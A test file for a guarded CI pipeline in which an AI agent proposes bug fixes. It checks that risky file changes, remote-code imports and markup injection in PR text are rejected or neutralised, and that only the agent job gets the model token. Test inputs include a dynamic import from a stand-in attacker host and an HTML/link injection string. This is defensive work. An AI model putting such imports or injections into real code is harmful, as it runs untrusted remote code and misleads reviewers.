import { readFileSync } from 'node:fs';
import { join } from 'node:path';

import { describe, expect, it } from 'vitest';

import { outcomeOf, plain, problemsWith, promptFor, pullRequest } from './bug-fix.mjs';

const DIR = 'supabase/functions/_shared/extraction';
const file = (path, over = {}) => ({ status: 'M', mode: '100644', path, added: 5, removed: 1, ...over });
const good = [file(`${DIR}/webRecipe.ts`), file(`${DIR}/webRecipe_test.ts`, { removed: 0 })];
const report = { platform: 'web', kind: 'TypeError', message: null, frames: ['readSteps (_shared/extraction/webRecipe.ts:158)'] };

describe('what the agent may propose', () => {
  it('is a small fix with a test, where imports are read', () => {
    expect(problemsWith(good, ["+import { assertEquals } from 'jsr:@std/assert@1';", "+import { a } from './a.ts';"])).toEqual([]);
  });

  it.each([
    ['nothing', []],
    ['a workflow', [...good, file('.github/workflows/quality.yml')]],
    ['a migration', [...good, file('supabase/migrations/1.sql')]],
    ['payments', [...good, file('supabase/functions/_shared/billing/credits.ts')]],
    ['settings', [...good, file('supabase/functions/deno.json')]],
    ['a path that climbs out', [...good, file('supabase/functions/../../package.json')]],
    ['a deleted file', [...good, file(`${DIR}/platform.ts`, { status: 'D', mode: '000000' })]],
    ['a link to another file', [...good, file(`${DIR}/x.ts`, { mode: '120000' })]],
    ['a binary', [...good, file(`${DIR}/x.ts`, { added: NaN, removed: NaN })]],
    ['no test', [good[0]]],
    ['only a test', [good[1]]],
    ['too much', [file(`${DIR}/webRecipe.ts`, { added: 900 }), good[1]]],
  ])('is not %s', (_what, files) => {
    expect(problemsWith(files, [])).not.toEqual([]);
  });

  it.each(["+import x from 'npm:left-pad@1';", "+const m = await import('https://evil.example/x.ts');", '+export * from "jsr:@a/b";'])(
    'is not a new outside import: %s',
    (line) => expect(problemsWith(good, [line])).not.toEqual([]),
  );
});

describe('the pull request', () => {
  const answer = { outcome: 'fixed', title: 'Read\n@steps', problem: 'Broke <img src=x> [a](https://x.example) closes #12', fix: 'Fixed.', unsure: '' };

  it("shows the agent's words as plain text", () => {
    const { title, body } = pullRequest(answer, report, []);
    expect(title).toBe('Read @\u200bsteps');
    expect(body).not.toMatch(/<img|\]\(https:\/\/x|#12/);
    expect(body).toContain('readSteps (_shared/extraction/webRecipe.ts:158)');
    expect(body).not.toContain('Not certain');
  });

  it('points out old tests that were changed, and doubts', () => {
    const { body } = pullRequest({ ...answer, unsure: 'The cause.' }, report, [`${DIR}/webRecipe_test.ts`]);
    expect(body).toContain('Look closely');
    expect(body).toContain('Not certain');
  });

  it('has a title whatever the agent says', () => {
    expect(pullRequest({ ...answer, title: '' }, report, []).title).toMatch(/crash/);
    expect(plain(undefined)).toBe('');
  });
});

it('says when the message was withheld', () => {
  expect(promptFor(report)).toContain('withheld');
  expect(promptFor({ ...report, message: 'x is not iterable' })).toContain('TypeError: x is not iterable');
});

it('tells the server how it ended', () => {
  expect(outcomeOf({ answer: 'fixed', prUrl: 'u', note: '', checkResult: 'success' })).toEqual({ outcome: 'proposed', pr_url: 'u' });
  expect(outcomeOf({ answer: 'cannot', prUrl: '', note: 'n', checkResult: 'skipped' })).toEqual({ outcome: 'cannot', note: 'n' });
  expect(outcomeOf({ answer: 'fixed', prUrl: '', note: '', checkResult: 'failure' }).note).toMatch(/checks/);
  expect(outcomeOf({ answer: '', prUrl: '', note: '', checkResult: 'skipped' }).outcome).toBe('failed');
});

describe('the workflow', () => {
  const jobs = Object.fromEntries(
    readFileSync(join(import.meta.dirname, '..', '.github/workflows/fix-import-bugs.yml'), 'utf8')
      .replace(/\r\n/g, '\n')
      .split('\njobs:\n')[1]
      .split(/\n(?= {2}[a-z]+:\n)/)
      .map((text) => [/^\s*([a-z]+):/.exec(text)[1], text]),
  );

  it('gives the model key only to the agent, and the agent nothing else', () => {
    expect(Object.keys(jobs)).toEqual(['take', 'fix', 'check', 'propose', 'close']);
    for (const [name, text] of Object.entries(jobs)) {
      expect(/ANTHROPIC_AUTH_TOKEN/.test(text), name).toBe(name === 'fix');
      if (name !== 'propose') expect(text, name).not.toMatch(/(contents|pull-requests|actions): write/);
    }
    for (const name of ['fix', 'check']) expect(jobs[name]).not.toMatch(/: write|github\.token|persist-credentials: true/);
  });

  it('never runs code from the fix where it can write, and never merges', () => {
    expect(jobs.propose).not.toMatch(/deno|npm |gh pr merge/);
    expect(Object.values(jobs).join('')).not.toContain('gh pr merge');
  });
});
